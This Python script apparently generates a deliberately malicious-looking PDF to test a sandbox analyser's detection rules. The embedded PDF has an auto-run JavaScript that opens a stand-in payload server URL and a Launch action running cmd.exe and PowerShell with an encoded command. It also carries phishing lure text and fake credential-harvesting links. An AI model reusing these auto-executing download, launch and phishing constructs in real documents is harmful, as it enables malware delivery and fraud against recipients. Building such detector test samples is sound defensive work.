"""
Creates a test suspicious PDF for demonstrating the Sandbox Simulation feature.
The file contains all the malicious structural markers the sandbox detects:
  - /JavaScript with eval() and unescape()
  - /OpenAction (auto-executes on open)
  - /Launch (tries to run cmd.exe)
  - /EmbeddedFile
  - /RichMedia
  - /XFA
  - Phishing keywords in visible text
  - Embedded URLs pointing to suspicious domains
"""

import os

# Raw PDF bytes crafted to include every suspicious marker the analyzer looks for
MALICIOUS_PDF = b"""\
%PDF-1.4
1 0 obj
<< /Type /Catalog /Pages 2 0 R /OpenAction 5 0 R /AcroForm 6 0 R >>
endobj

2 0 obj
<< /Type /Pages /Kids [3 0 R] /Count 1 >>
endobj

3 0 obj
<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R >>
endobj

4 0 obj
<< /Length 450 >>
stream
BT
/F1 13 Tf
50 750 Td
(URGENT: Your account has been suspended!) Tj
0 -28 Td
(Please verify your account immediately or it will be permanently deleted.) Tj
0 -28 Td
(Click here to restore access: http://secure-verify-account.tk/login?token=abc123) Tj
0 -28 Td
(Act now - limited time offer - final notice - invoice attached) Tj
0 -28 Td
(Wire transfer required to: http://bitcoinpay.evil-domain.xyz/pay) Tj
0 -28 Td
(Confirm your identity: http://amaz0n-phish.click/verify?session=xyz) Tj
0 -28 Td
(Gift card payment accepted. Western union also accepted.) Tj
ET
endstream
endobj

5 0 obj
<< /Type /Action /S /JavaScript /JS (
  var malwareUrl = 'http://evil-payload-server.xyz/stage2.bin';
  eval(unescape('%61%6c%65%72%74%28%22%50%57%4e%45%44%22%29'));
  unescape('%73%68%65%6c%6c%65%78%65%63');
  app.launchURL(malwareUrl, true);
) >>
endobj

6 0 obj
<< /AA << /WC 7 0 R /DC 8 0 R >> /XFA 9 0 R >>
endobj

7 0 obj
<< /Type /Action /S /Launch
   /Win << /F (cmd.exe) /P (/c powershell.exe -ExecutionPolicy Bypass -EncodedCommand JABjAGwAaQBlAG4AdAAgAD0A) >>
>>
endobj

8 0 obj
<< /Type /Action /S /JavaScript /JS (this.exportDataObject({cName: "payload", nLaunch: 2})) >>
endobj

9 0 obj
<< /EmbeddedFile /RichMedia >>
stream
EMBEDDED_PAYLOAD_DATA_HERE_MZ_PE_HEADER
endstream
endobj

/FlateDecode /FlateDecode /FlateDecode /FlateDecode /FlateDecode
/FlateDecode /FlateDecode /FlateDecode /FlateDecode /FlateDecode
/LZWDecode /LZWDecode /LZWDecode

xref
0 10
0000000000 65535 f
trailer
<< /Size 10 /Root 1 0 R >>
startxref
2048
%%EOF
"""

out_path = os.path.join(
    os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
    "test_malicious_invoice.pdf"
)

with open(out_path, "wb") as f:
    f.write(MALICIOUS_PDF)

size_kb = len(MALICIOUS_PDF) / 1024
print(f"[OK] Created: {out_path}")
print(f"     Size   : {size_kb:.1f} KB")
print()
print("Signals this file will trigger:")
print("  - /JavaScript with eval() + unescape() calls")
print("  - /OpenAction  (auto-executes JS on document open)")
print("  - /Launch      (tries to run cmd.exe + PowerShell)")
print("  - /EmbeddedFile (payload inside PDF)")
print("  - /RichMedia   (Flash/video exploit vector)")
print("  - /XFA         (common exploit vehicle)")
print("  - 11 compressed streams (/FlateDecode heavy encoding)")
print("  - 3 phishing URLs embedded in text")
print("  - Phishing keywords: 'urgent', 'verify', 'wire transfer', 'bitcoin', 'gift card', 'western union'")
print()
print("Expected verdict: HIGH (100/100)")
print(f"\nUpload from: {out_path}")
